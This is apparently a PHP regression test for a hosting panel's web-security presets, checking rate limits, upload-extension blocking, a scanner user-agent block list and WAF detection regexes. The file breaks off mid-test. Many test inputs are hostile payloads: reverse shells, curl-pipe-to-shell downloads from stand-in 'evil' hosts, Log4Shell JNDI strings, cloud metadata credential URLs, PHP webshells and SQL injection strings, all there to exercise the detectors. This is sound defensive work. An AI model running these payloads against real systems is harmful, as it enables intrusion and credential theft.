<?php
/**
 * 预设安全保护 API 回归（安全 / 可靠性 / 低负载）。
 *
 * SecpresetAPI 提供 strict（默认严格）与 balanced 两档预设：一键为站点写入
 * 防 CC（mark_anti_cc + 静态后缀白名单）、SQL 注入参数拦截（mark_param）、
 * 危险脚本上传拦截（mark_post_file）、敏感路径拒绝（acl_reg_path）访问链，
 * 全部通过 Access 访问控制层下发。测试覆盖：
 *   1. 预设定义与阈值（严格比均衡更严格）；
 *   2. 首次应用生成完整链并挂载 BEGIN，最终只发一次 updateVhostSyncseq；
 *   3. 再次应用幂等：零新增写链、零同步触发；
 *   4. 单条写链失败时如实返回失败项与错误，不虚报成功；
 *   5. applyAll 汇总多站点、支持失败站点报告；applyForNewVhost 按设置决定；
 *   6. 非法站点名/模式被拒绝；
 *   7. 后台控制器、模板、新建站点钩子、宿主预设脚本接线。
 */
$root = dirname(__DIR__, 2);
$web = $root . '/data/kangle/nodewww/webftp';

require_once __DIR__ . '/../../data/kangle/nodewww/webftp/framework/api.php';
if (!function_exists('load_lib')) {
	function load_lib($module)
	{
	}
}
if (!function_exists('apicall')) {
	function apicall($module, $method, $args = null)
	{
		$GLOBALS['pf_apicalls'][] = array($module, $method, $args);

		if ($module === 'vhost' && $method === 'updateVhostSyncseq') {
			return true;
		}

		return true;
	}
}
if (!function_exists('daocall')) {
	function daocall($module, $method, $args = null)
	{
		if ($module === 'setting' && $method === 'get') {
			$key = is_array($args) && isset($args[0]) ? strval($args[0]) : 'security_preset_mode';

			if ($key === 'cdn_preset_mode') {
				return isset($GLOBALS['pf_cdn_mode']) ? $GLOBALS['pf_cdn_mode'] : '';
			}

			return isset($GLOBALS['pf_setting_mode']) ? $GLOBALS['pf_setting_mode'] : '';
		}

		if ($module === 'vhost' && $method === 'listVhostNotcdn') {
			return isset($GLOBALS['pf_vhosts']) ? $GLOBALS['pf_vhosts'] : array();
		}

		if ($module === 'vhostinfo' && $method === 'getInfo') {
			return isset($GLOBALS['pf_domains']) ? $GLOBALS['pf_domains'] : array();
		}

		if ($module === 'vhost' && $method === 'getVhost') {
			return array('port' => isset($GLOBALS['pf_port']) ? strval($GLOBALS['pf_port']) : '');
		}

		return true;
	}
}

$GLOBALS['pf_domains'] = array(array('name' => 'example.com'), array('name' => 'www.example.com'));
$GLOBALS['pf_setting_mode'] = '';
$GLOBALS['pf_port'] = '';

class PresetFakeAccess
{
	public $vhost;
	public $access;
	private $stateKey;

	public function __construct($vh, $access = 'request')
	{
		$this->vhost = strval($vh);
		$this->access = strval($access);
		$this->stateKey = ($this->access === 'response') ? $this->vhost . '|response' : $this->vhost;

		if (!isset($GLOBALS['pf_state'][$this->stateKey])) {
			$GLOBALS['pf_state'][$this->stateKey] = array(
				'tables' => array(),
				'chains' => array(),
				'fail_tables' => array(),
				'fail_chains' => array(),
			);
		}
	}

	private function &st()
	{
		return $GLOBALS['pf_state'][$this->stateKey];
	}

	private function record($method, $args)
	{
		$GLOBALS['pf_calls'][] = array('vhost' => $this->vhost, 'method' => $method, 'args' => $args);
	}

	public function listTable($strict = false)
	{
		$this->record('listTable', array());
		$s = &$this->st();
		if (!empty($s['fail_list'])) {
			return $strict ? false : array();
		}
		return array_keys($s['tables']);
	}

	public function addTable($table)
	{
		$this->record('addTable', array($table));
		$s = &$this->st();

		if (in_array($table, $s['fail_tables'], true)) {
			return false;
		}

		$s['tables'][$table] = true;
		return true;
	}

	public function findChain($table, $name)
	{
		$this->record('findChain', array($table, $name));
		$s = &$this->st();
		return !empty($s['chains'][$table][$name]);
	}

	public function addChain($table, $arr, $models = null)
	{
		$this->record('addChain', array($table, $arr, $models));
		$s = &$this->st();
		$name = isset($arr['name']) ? strval($arr['name']) : '';

		if (in_array($table . '|' . $name, $s['fail_chains'], true)) {
			return false;
		}

		$s['chains'][$table][$name] = array('arr' => $arr, 'models' => $models);
		return true;
	}

	public function editChain($table, $arr, $models = null)
	{
		$this->record('editChain', array($table, $arr, $models));
		$s = &$this->st();
		$name = isset($arr['name']) ? strval($arr['name']) : '';

		if (in_array($table . '|' . $name, $s['fail_chains'], true)) {
			return false;
		}

		$s['chains'][$table][$name] = array('arr' => $arr, 'models' => $models);
		return true;
	}

	public function delChainByName($table, $name)
	{
		$this->record('delChainByName', array($table, $name));
		$s = &$this->st();
		unset($s['chains'][$table][$name]);
		return true;
	}
}

class Access extends PresetFakeAccess
{
}

$apiFile = $web . '/framework/api/secpreset.api.php';
$pass = 0;
$fail = 0;
function preset_check($label, $actual, $expected = true)
{
	global $pass, $fail;
	if ($actual === $expected) {
		++$pass;
		echo "[PASS] $label\n";
	}
	else {
		++$fail;
		echo '[FAIL] ' . $label . ' expected=' . var_export($expected, true)
			. ' actual=' . var_export($actual, true) . "\n";
	}
}

preset_check('framework/api/secpreset.api.php 存在', is_file($apiFile));
if (is_file($apiFile)) {
	require_once $apiFile;
}

if (class_exists('SecpresetAPI')) {
	$api = new SecpresetAPI();
	$presets = $api->presets();
	preset_check('预设包含 strict 与 balanced',
		isset($presets['strict'], $presets['balanced']));
	preset_check('严格防 CC 阈值 20 次/10 秒',
		isset($presets['strict']['cc'])
		&& intval($presets['strict']['cc']['request']) === 20
		&& intval($presets['strict']['cc']['second']) === 10);
	preset_check('均衡防 CC 阈值 50 次/10 秒',
		isset($presets['balanced']['cc'])
		&& intval($presets['balanced']['cc']['request']) === 50
		&& intval($presets['balanced']['cc']['second']) === 10);
	preset_check('严格预设包含危险脚本上传后缀',
		in_array('php', $presets['strict']['upload'], true)
		&& in_array('phtml', $presets['strict']['upload'], true)
		&& in_array('jsp', $presets['strict']['upload'], true)
		&& in_array('asp', $presets['strict']['upload'], true));
	preset_check('严格预设对上传脚本后缀覆盖不少于均衡档',
		count($presets['strict']['upload']) >= count($presets['balanced']['upload']));
	preset_check('均衡预设同步拦截 cgi/sh/cfm/ashx/asmx 高风险后缀',
		in_array('cgi', $presets['balanced']['upload'], true)
		&& in_array('sh', $presets['balanced']['upload'], true)
		&& in_array('cfm', $presets['balanced']['upload'], true)
		&& in_array('ashx', $presets['balanced']['upload'], true)
		&& in_array('asmx', $presets['balanced']['upload'], true));
	preset_check('严格/均衡预设在参数污染上限上分档（128 / 256）',
		isset($presets['strict']['param_guard'], $presets['balanced']['param_guard'])
		&& intval($presets['strict']['param_guard']['max_count']) === 128
		&& intval($presets['balanced']['param_guard']['max_count']) === 256);
	preset_check('扫描器 UA 规则扩展覆盖 xray/burp/netsparker/dirsearch/shodan',
		strpos($presets['strict']['scanners'], 'xray') !== false
		&& strpos($presets['strict']['scanners'], 'burp') !== false
		&& strpos($presets['strict']['scanners'], 'netsparker') !== false
		&& strpos($presets['strict']['scanners'], 'dirsearch') !== false
		&& strpos($presets['strict']['scanners'], 'shodan') !== false
		&& strpos($presets['balanced']['scanners'], 'xray') !== false);
	preset_check('扫描器 UA 规则扩展覆盖 katana/httpx/naabu/dnsx/gau/waybackurls/theharvester/metasploit',
		strpos($presets['strict']['scanners'], 'katana') !== false
		&& strpos($presets['strict']['scanners'], 'httpx') !== false
		&& strpos($presets['strict']['scanners'], 'naabu') !== false
		&& strpos($presets['strict']['scanners'], 'dnsx') !== false
		&& strpos($presets['strict']['scanners'], 'gau') !== false
		&& strpos($presets['strict']['scanners'], 'waybackurls') !== false
		&& strpos($presets['strict']['scanners'], 'theharvester') !== false
		&& strpos($presets['strict']['scanners'], 'metasploit') !== false
		&& strpos($presets['balanced']['scanners'], 'katana') !== false
		&& preg_match('~' . $presets['strict']['scanners'] . '~i', 'Mozilla/5.0 (compatible; httpx/1.0)') === 1
		&& preg_match('~' . $presets['strict']['scanners'] . '~i', 'Mozilla/5.0 (compatible; katana/1.0)') === 1);
	preset_check('扫描器 UA 规则扩展覆盖 dirb/kiterunner/commix/hakrawler/wafw00f 等',
		strpos($presets['strict']['scanners'], 'dirb') !== false
		&& strpos($presets['strict']['scanners'], 'kiterunner') !== false
		&& strpos($presets['strict']['scanners'], 'commix') !== false
		&& strpos($presets['strict']['scanners'], 'hakrawler') !== false
		&& strpos($presets['strict']['scanners'], 'wafw00f') !== false
		&& strpos($presets['strict']['scanners'], 'xsstrike') !== false
		&& strpos($presets['strict']['scanners'], 'paramspider') !== false
		&& strpos($presets['balanced']['scanners'], 'kiterunner') !== false
		&& preg_match('~' . $presets['strict']['scanners'] . '~i', 'Mozilla/5.0 (compatible; kiterunner/1.0)') === 1
		&& preg_match('~' . $presets['strict']['scanners'] . '~i', 'Mozilla/5.0 (compatible; dirb/2.0)') === 1);
	preset_check('扫描器 UA 规则扩展覆盖 fscan/afrog/goby/yakit/vulmap/rustscan',
		strpos($presets['strict']['scanners'], 'fscan') !== false
		&& strpos($presets['strict']['scanners'], 'afrog') !== false
		&& strpos($presets['strict']['scanners'], 'goby') !== false
		&& strpos($presets['strict']['scanners'], 'yakit') !== false
		&& strpos($presets['strict']['scanners'], 'vulmap') !== false
		&& strpos($presets['strict']['scanners'], 'rustscan') !== false
		&& strpos($presets['balanced']['scanners'], 'fscan') !== false
		&& preg_match('~' . $presets['strict']['scanners'] . '~i', 'Mozilla/5.0 (compatible; fscan/1.8)') === 1);

	$sql = $api->sqlPattern();
	preset_check('SQL 注入正则覆盖 union/select/outfile/information_schema',
		is_string($sql) && stripos($sql, 'union') !== false && stripos($sql, 'select') !== false
		&& stripos($sql, 'outfile') !== false && stripos($sql, 'information_schema') !== false);
	preset_check('SQL 注入正则覆盖报错注入与恒真式',
		is_string($sql) && stripos($sql, 'extractvalue') !== false
		&& stripos($sql, 'updatexml') !== false
		&& strpos($sql, '(or|and)') !== false);
	preset_check('SQL 注入正则不含 XML 属性危险字符',
		is_string($sql) && !preg_match('/[\'"<>&]|]]>/', $sql));
	preset_check('SQL 注入正则扩展覆盖排序注入/版本探测/LOAD DATA/存储过程',
		is_string($sql) && stripos($sql, 'order[[:space:]]+by') !== false
		&& stripos($sql, '@@version') !== false
		&& stripos($sql, 'dumpfile') !== false
		&& stripos($sql, 'load[[:space:]]+data') !== false
		&& stripos($sql, 'procedure[[:space:]]+analyse') !== false);
	$sqlRe = '~' . $sql . '~i';
	preset_check('SQL 注入正则扩展覆盖盲注/报错/系统指纹与十六进制恒真',
		is_string($sql) && stripos($sql, 'group_concat') !== false
		&& stripos($sql, '@@datadir') !== false
		&& stripos($sql, 'pg_catalog') !== false
		&& stripos($sql, 'sqlite_master') !== false
		&& stripos($sql, 'pg_read_file') !== false
		&& stripos($sql, 'openrowset') !== false
		&& stripos($sql, '0x[0-9a-f]+') !== false
		&& preg_match($sqlRe, '1 union distinct select 1') === 1
		&& preg_match($sqlRe, 'if(1=1,sleep(1),0)') === 1
		&& preg_match($sqlRe, 'case when 1=1 then 1 end') === 1
		&& preg_match($sqlRe, 'or 0x1=0x1') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖 COPY PROGRAM/dblink/数据库文件与注册表函数',
		is_string($sql) && stripos($sql, 'copy[[:space:]]') !== false
		&& stripos($sql, 'dblink') !== false
		&& stripos($sql, 'xp_dirtree') !== false
		&& stripos($sql, 'sp_oacreate') !== false
		&& stripos($sql, 'utl_file') !== false
		&& stripos($sql, 'utl_inaddr') !== false
		&& preg_match($sqlRe, 'copy users from program') === 1
		&& preg_match($sqlRe, 'dblink(host=x)') === 1
		&& preg_match($sqlRe, 'xp_dirtree x') === 1
		&& preg_match($sqlRe, 'select user_id') === 0);
	preset_check('SQL 注入正则覆盖 /**/ 注释混淆绕过',
		is_string($sql) && strpos($sql, '/\*[^*]') !== false
		&& preg_match($sqlRe, '1 union/**/select 1') === 1
		&& preg_match($sqlRe, 'select/**/1/**/from/**/users') === 1
		&& preg_match($sqlRe, '1 or/**/1=1') === 1
		&& preg_match($sqlRe, 'order/**/by/**/1') === 1
		&& preg_match($sqlRe, 'sleep/**/(5)') === 1
		&& preg_match($sqlRe, 'benchmark/**/(1000000,md5(1))') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则覆盖注释分隔的写入/盲注/报错子句',
		is_string($sql)
		&& preg_match($sqlRe, 'select 1 into/**/outfile x') === 1
		&& preg_match($sqlRe, 'select 1 into/**/dumpfile x') === 1
		&& preg_match($sqlRe, 'load/**/data/**/local infile x') === 1
		&& preg_match($sqlRe, 'group/**/by/**/1') === 1
		&& preg_match($sqlRe, 'waitfor/**/delay x') === 1
		&& preg_match($sqlRe, 'extractvalue/**/(1,x)') === 1
		&& preg_match($sqlRe, 'updatexml/**/(1,x,y)') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则覆盖 MySQL 版本注释绕过',
		is_string($sql)
		&& preg_match($sqlRe, '1 /*!50000union*/ /*!50000select*/ 1') === 1
		&& preg_match($sqlRe, '/*!50000or*/ 1=1') === 1
		&& preg_match($sqlRe, '/*!50000sleep*/ (5)') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则覆盖 PostgreSQL 文件读取/目录函数',
		is_string($sql)
		&& preg_match($sqlRe, 'select pg_read_binary_file(1)') === 1
		&& preg_match($sqlRe, 'select pg_ls_dir(1)') === 1
		&& preg_match($sqlRe, 'select pg_stat_file(1)') === 1
		&& preg_match($sqlRe, 'select user_id') === 0);
	preset_check('SQL 注入正则扩展覆盖 SQLite 扩展加载/扩展过程与 PostgreSQL 命令执行',
		is_string($sql)
		&& stripos($sql, 'load_extension') !== false
		&& stripos($sql, 'xp_reg') !== false
		&& stripos($sql, 'sp_addextendedproc') !== false
		&& stripos($sql, 'dbms_java') !== false
		&& stripos($sql, 'utl_smtp') !== false
		&& preg_match($sqlRe, 'select load_extension(1)') === 1
		&& preg_match($sqlRe, 'exec xp_regread x') === 1
		&& preg_match($sqlRe, 'exec sp_addextendedproc x') === 1
		&& preg_match($sqlRe, 'select pg_execute_server_program(1)') === 1
		&& preg_match($sqlRe, 'select pg_sleep/**/(5)') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖引号包裹恒真式绕过',
		is_string($sql)
		&& preg_match($sqlRe, "1 or '1'='1") === 1
		&& preg_match($sqlRe, '1 and "1"="1"') === 1
		&& preg_match($sqlRe, "admin' or '1'='1") === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖 dblink_* / OPENdatasource / WAITFOR TIME',
		is_string($sql)
		&& preg_match($sqlRe, 'select dblink_connect(1)') === 1
		&& preg_match($sqlRe, 'select opendatasource(1)') === 1
		&& preg_match($sqlRe, 'waitfor time 00:00:05') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖 sp_executesql 与 OPENQUERY',
		is_string($sql)
		&& preg_match($sqlRe, 'exec sp_executesql Nselect 1') === 1
		&& preg_match($sqlRe, 'select * from openquery(linked, x)') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖 sysobjects/all_tables/dba_users 枚举',
		is_string($sql)
		&& preg_match($sqlRe, 'sysobjects') === 1
		&& preg_match($sqlRe, 'all_tables') === 1
		&& preg_match($sqlRe, 'dba_users') === 1
		&& preg_match($sqlRe, 'select * from sysobjects') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖 mysql.user/pg_shadow/pg_authid 系统表',
		is_string($sql)
		&& preg_match($sqlRe, 'mysql.user') === 1
		&& preg_match($sqlRe, 'pg_shadow') === 1
		&& preg_match($sqlRe, 'pg_authid') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖引号字母恒真式',
		is_string($sql)
		&& preg_match($sqlRe, "1 or 'a'='a'") === 1
		&& preg_match($sqlRe, '1 and "abc"="abc"') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖 MSSQL sys.dm_* 动态管理视图枚举',
		is_string($sql)
		&& preg_match($sqlRe, 'sys.dm_exec_requests') === 1
		&& preg_match($sqlRe, 'sys.dm_os_sys_info') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖 @@sql_mode/@@tmpdir/@@port 系统变量探测',
		is_string($sql)
		&& preg_match($sqlRe, 'select @@sql_mode') === 1
		&& preg_match($sqlRe, 'select @@tmpdir') === 1
		&& preg_match($sqlRe, 'select @@port') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	preset_check('SQL 注入正则扩展覆盖 floor/exp/GTID 与 PostgreSQL 终止会话函数',
		is_string($sql)
		&& preg_match($sqlRe, '1 and floor(rand(0)*2)=1') === 1
		&& preg_match($sqlRe, 'exp(~(select version()))') === 1
		&& preg_match($sqlRe, 'GTID_SUBSET(@@version,1)') === 1
		&& preg_match($sqlRe, 'select pg_terminate_backend(123)') === 1
		&& preg_match($sqlRe, 'hello world') === 0);
	$exploit = $api->exploitPattern();
	preset_check('漏洞利用载荷正则覆盖 JNDI/混淆/封装器/命令注入/LFI 且 XML 安全',
		is_string($exploit)
		&& strpos($exploit, 'jndi') !== false
		&& strpos($exploit, 'lower:j') !== false
		&& strpos($exploit, 'php://') !== false
		&& strpos($exploit, 'etc/(?:passwd') !== false
		&& strpos($exploit, 'wget') !== false
		&& !preg_match('/[\'"<>&]|]]>/', $exploit));
	$exploitRe = '~' . $exploit . '~i';
	preset_check('漏洞利用正则命中 Log4Shell/JNDI 混淆与 PHP 封装器/命令注入',
		strlen($exploitRe) > 2
		&& preg_match($exploitRe, '${jndi:ldap://evil/a}') === 1
		&& preg_match($exploitRe, '${${lower:j}ndi:rmi://evil/a}') === 1
		&& preg_match($exploitRe, 'php://filter/convert.base64-encode/resource=index.php') === 1
		&& preg_match($exploitRe, 'data://text/plain;base64,PD9waHA=') === 1
		&& preg_match($exploitRe, ';wget http://evil/a') === 1
		&& preg_match($exploitRe, '`id`') === 1
		&& preg_match($exploitRe, '/etc/passwd') === 1);
	preset_check('漏洞利用正则不误伤普通参数值',
		preg_match($exploitRe, 'hello world') === 0
		&& preg_match($exploitRe, 'color=blue') === 0
		&& preg_match($exploitRe, 'order_id=12345') === 0);
	preset_check('漏洞利用正则扩展覆盖 Spring4Shell/Struts2/Shellshock/云元数据/LFI 配置',
		is_string($exploit)
		&& strpos($exploit, 'class\.module\.classLoader') !== false
		&& strpos($exploit, '%\{#') !== false
		&& strpos($exploit, '#_memberAccess') !== false
		&& strpos($exploit, '169\.254\.169\.254') !== false
		&& strpos($exploit, 'metadata\.google\.internal') !== false
		&& strpos($exploit, 'WEB-INF/web\.xml') !== false
		&& strpos($exploit, '\.ssh/id_rsa') !== false
		&& strpos($exploit, 'proc/self/(?:environ|cmdline|fd|maps|root|status)') !== false
		&& strpos($exploit, 'php://(?:filter|input|expect|fd)') !== false
		&& !preg_match('/[\'"<>&]|]]>/', $exploit)
		&& preg_match($exploitRe, 'class.module.classLoader.URLs[0]=x') === 1
		&& preg_match($exploitRe, '%{#a=@java.lang.Runtime@getRuntime()}') === 1
		&& preg_match($exploitRe, '() { :; }; /bin/bash -c id') === 1
		&& preg_match($exploitRe, 'http://169.254.169.254/latest/meta-data/') === 1
		&& preg_match($exploitRe, 'http://100.100.100.200/latest/meta-data') === 1
		&& preg_match($exploitRe, '/WEB-INF/web.xml') === 1
		&& preg_match($exploitRe, '/.ssh/id_rsa') === 1
		&& preg_match($exploitRe, '/proc/self/cmdline') === 1);
	preset_check('漏洞利用正则扩展覆盖 XXE/反序列化/SSTI/本地文件协议且不误伤',
		is_string($exploit)
		&& strpos($exploit, 'ENTITY[[:space:]]') !== false
		&& strpos($exploit, 'SYSTEM[[:space:]]') !== false
		&& strpos($exploit, 'rO0AB') !== false
		&& strpos($exploit, 'O:[0-9]+:') !== false
		&& strpos($exploit, '\\$\\{[0-9]+') !== false
		&& strpos($exploit, '#\\s*\\(') !== false
		&& strpos($exploit, '__class__') !== false
		&& strpos($exploit, 'file:///(?:etc|proc|var|home|root|www)') !== false
		&& !preg_match('/[\'"<>&]|]]>/', $exploit)
		&& preg_match($exploitRe, '<!ENTITY xxe SYSTEM \"file:///etc/passwd\">') === 1
		&& preg_match($exploitRe, 'SYSTEM \"expect://id\"') === 1
		&& preg_match($exploitRe, 'rO0ABXQABHRlc3Q=') === 1
		&& preg_match($exploitRe, 'O:8:\"stdClass\":1:{s:1:\"a\";}') === 1
		&& preg_match($exploitRe, '\\${7*7}') === 1
		&& preg_match($exploitRe, '\\${T(java.lang.Runtime)}') === 1
		&& preg_match($exploitRe, '{{config.__class__.__init__}}') === 1
		&& preg_match($exploitRe, 'file:///etc/passwd') === 1
		&& preg_match($exploitRe, 'hello world') === 0);
	preset_check('漏洞利用正则扩展覆盖直接命令/反向连接/编码管道/其他敏感文件',
		is_string($exploit)
		&& strpos($exploit, 'base64[[:space:]]+') !== false
		&& strpos($exploit, '/dev/(?:tcp|udp)/') !== false
		&& strpos($exploit, '169\.254\.170\.2') !== false
		&& strpos($exploit, 'boot\.ini') !== false
		&& strpos($exploit, 'proc/self/(?:environ|cmdline|fd|maps|root|status)') !== false
		&& !preg_match('/[\'"<>&]|]]>/', $exploit)
		&& preg_match($exploitRe, '/a;id') === 1
		&& preg_match($exploitRe, '/a;whoami') === 1
		&& preg_match($exploitRe, 'bash -c /dev/tcp/1.2.3.4/80') === 1
		&& preg_match($exploitRe, 'base64 -d | sh') === 1
		&& preg_match($exploitRe, 'http://169.254.170.2/v2/credentials') === 1
		&& preg_match($exploitRe, '/proc/self/maps') === 1
		&& preg_match($exploitRe, 'C:/boot.ini') === 1
		&& preg_match($exploitRe, 'hello world') === 0);
	preset_check('漏洞利用正则扩展覆盖 CRLF 响应拆分与 NoSQL where/function 注入',
		is_string($exploit)
		&& strpos($exploit, '%0d%0a') !== false
		&& strpos($exploit, '$where') !== false
		&& strpos($exploit, '$function') !== false
		&& preg_match($exploitRe, 'foo%0d%0aSet-Cookie:x') === 1
		&& preg_match($exploitRe, '{"$where":"1"}') === 1
		&& preg_match($exploitRe, '{"$function":"x"}') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 SpEL/OGNL 表达式与 gopher/dict SSRF',
		is_string($exploit)
		&& strpos($exploit, 'java\\.lang\\.') !== false
		&& strpos($exploit, '@java\\.lang\\.') !== false
		&& strpos($exploit, 'gopher|dict') !== false
		&& preg_match($exploitRe, '#{T(java.lang.Runtime).getRuntime().exec("id")}') === 1
		&& preg_match($exploitRe, '*{T(java.lang.Runtime).getRuntime().exec(1)}') === 1
		&& preg_match($exploitRe, '%{(#rt=@java.lang.Runtime@getRuntime().exec(1))}') === 1
		&& preg_match($exploitRe, 'gopher://127.0.0.1:6379/_INFO') === 1
		&& preg_match($exploitRe, 'dict://127.0.0.1:11211/stat') === 1
		&& preg_match($exploitRe, '#{normal}') === 0
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 Log4j 混淆 Lookup/ldap-rmi SSRF/编码命令',
		is_string($exploit)
		&& strpos($exploit, 'lower:[a-z]') !== false
		&& strpos($exploit, '::-j') !== false
		&& strpos($exploit, 'ldap|ldaps|rmi|iiop') !== false
		&& strpos($exploit, 'urlcache') !== false
		&& preg_match($exploitRe, '${${lower:e}nv:FOO}') === 1
		&& preg_match($exploitRe, '${${upper:d}ns:53}') === 1
		&& preg_match($exploitRe, '${::-j}ndi:x') === 1
		&& preg_match($exploitRe, 'ldap://127.0.0.1:389/a') === 1
		&& preg_match($exploitRe, 'rmi://127.0.0.1:1099/x') === 1
		&& preg_match($exploitRe, 'powershell -enc SQBFAFgASQBFAFgA') === 1
		&& preg_match($exploitRe, 'certutil -urlcache -f http://evil/a') === 1
		&& preg_match($exploitRe, 'ldap-user') === 0
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 glob/compress.zlib/zlib/ogg/rar 封装器',
		is_string($exploit)
		&& strpos($exploit, 'glob|compress\\.zlib|zlib|ogg|rar') !== false
		&& preg_match($exploitRe, 'glob:///var/www/*') === 1
		&& preg_match($exploitRe, 'compress.zlib:///tmp/data.txt') === 1
		&& preg_match($exploitRe, 'zlib:///tmp/data.txt') === 1
		&& preg_match($exploitRe, 'ogg:///tmp/a') === 1
		&& preg_match($exploitRe, 'rar:///tmp/a') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖带参数 PowerShell/SSTI/反序列化标签与 Runtime 调用',
		is_string($exploit)
		&& strpos($exploit, 'freemarker\\.template\\.utility') !== false
		&& strpos($exploit, '!!(?:javax|java)') !== false
		&& strpos($exploit, 'ProcessBuilder') !== false
		&& preg_match($exploitRe, 'powershell -nop -w hidden -enc SQBFAFgASQBFAFgA') === 1
		&& preg_match($exploitRe, 'freemarker.template.utility.Execute') === 1
		&& preg_match($exploitRe, '$class.inspect("java.lang.Runtime")') === 1
		&& preg_match($exploitRe, '!!javax.script.ScriptEngineManager') === 1
		&& preg_match($exploitRe, 'Runtime.getRuntime().exec("id")') === 1
		&& preg_match($exploitRe, 'new java.lang.ProcessBuilder("id")') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 .NET/Fastjson/容器 proc/docker.sock/IMDSv6 与 cmd /c',
		is_string($exploit)
		&& strpos($exploit, 'AAEAAAD/////') !== false
		&& strpos($exploit, 'TemplatesImpl|JdbcRowSetImpl') !== false
		&& strpos($exploit, 'docker\\.sock') !== false
		&& strpos($exploit, 'fd00:ec2::254') !== false
		&& preg_match($exploitRe, 'AAEAAAD/////AQAAAAAAAAAMAgAAAE') === 1
		&& preg_match($exploitRe, 'com.sun.rowset.JdbcRowSetImpl') === 1
		&& preg_match($exploitRe, 'TemplatesImpl') === 1
		&& preg_match($exploitRe, '/proc/1/environ') === 1
		&& preg_match($exploitRe, '/proc/self/mountinfo') === 1
		&& preg_match($exploitRe, '/proc/self/cgroup') === 1
		&& preg_match($exploitRe, '/var/run/docker.sock') === 1
		&& preg_match($exploitRe, 'http://[fd00:ec2::254]/latest/meta-data/') === 1
		&& preg_match($exploitRe, 'cmd /c whoami') === 1
		&& preg_match($exploitRe, 'cmd.exe /c dir') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 PHP 一句话 Webshell 与 Python pickle 载荷',
		is_string($exploit)
		&& strpos($exploit, 'eval|assert|system') !== false
		&& strpos($exploit, '%80%0[45]%95') !== false
		&& preg_match($exploitRe, 'eval($_POST[cmd])') === 1
		&& preg_match($exploitRe, 'assert($_REQUEST[x])') === 1
		&& preg_match($exploitRe, 'system($_GET[c])') === 1
		&& preg_match($exploitRe, '%80%04%95%00%00') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 shell -c/nc -e/curl|sh 下载执行',
		is_string($exploit)
		&& preg_match($exploitRe, '/bin/sh -c id') === 1
		&& preg_match($exploitRe, 'bash -c whoami') === 1
		&& preg_match($exploitRe, 'nc -e /bin/sh 1.2.3.4 80') === 1
		&& preg_match($exploitRe, 'ncat -e /bin/bash 1.2.3.4 80') === 1
		&& preg_match($exploitRe, 'curl http://evil/a | sh') === 1
		&& preg_match($exploitRe, 'wget -qO- http://evil/a | bash') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 socat/解释器 -c/-e 与 Windows LOLBins',
		is_string($exploit)
		&& preg_match($exploitRe, 'socat TCP:1.2.3.4:80 EXEC:/bin/sh') === 1
		&& preg_match($exploitRe, 'php -r system(1)') === 1
		&& preg_match($exploitRe, 'python -c import os') === 1
		&& preg_match($exploitRe, 'node -e require(1)') === 1
		&& preg_match($exploitRe, 'mshta http://evil/a.hta') === 1
		&& preg_match($exploitRe, 'rundll32 javascript:alert(1)') === 1
		&& preg_match($exploitRe, 'regsvr32 /s /u http://evil/a.dll') === 1
		&& preg_match($exploitRe, 'wmic process call create calc') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖孤立 CR/LF 头注入与 PowerShell -c/-Command',
		is_string($exploit)
		&& preg_match($exploitRe, 'foo%0aSet-Cookie:x') === 1
		&& preg_match($exploitRe, 'foo%0dLocation:http://evil') === 1
		&& preg_match($exploitRe, 'foo%0aContent-Type:text/html') === 1
		&& preg_match($exploitRe, 'powershell -nop -c iwr http://evil/a') === 1
		&& preg_match($exploitRe, 'pwsh -Command Write-Host 1') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 dns:// JNDI/SSRF 协议',
		is_string($exploit)
		&& preg_match($exploitRe, 'dns://evil.example/a') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 /etc/group 敏感文件',
		is_string($exploit)
		&& preg_match($exploitRe, '/etc/group') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖 Commons Text script/url/dns/file Lookup',
		is_string($exploit)
		&& preg_match($exploitRe, '${script:javascript:java.lang.System.exit(1)}') === 1
		&& preg_match($exploitRe, '${url:UTF-8:http://evil/a}') === 1
		&& preg_match($exploitRe, '${dns:address|evil.example}') === 1
		&& preg_match($exploitRe, '${file:UTF-8:/tmp/x}') === 1
		&& preg_match($exploitRe, 'normal-value') === 0);
	preset_check('漏洞利用正则扩展覆盖脚本后缀空字节截断',
		is_string($exploit)
		&& preg_match($exploitRe, 'shell.php%00.jpg') === 1
		&& preg_match($exploitRe, 'x.phtml%00') === 1
		&& preg_match($exploitRe, 'file.php') === 0
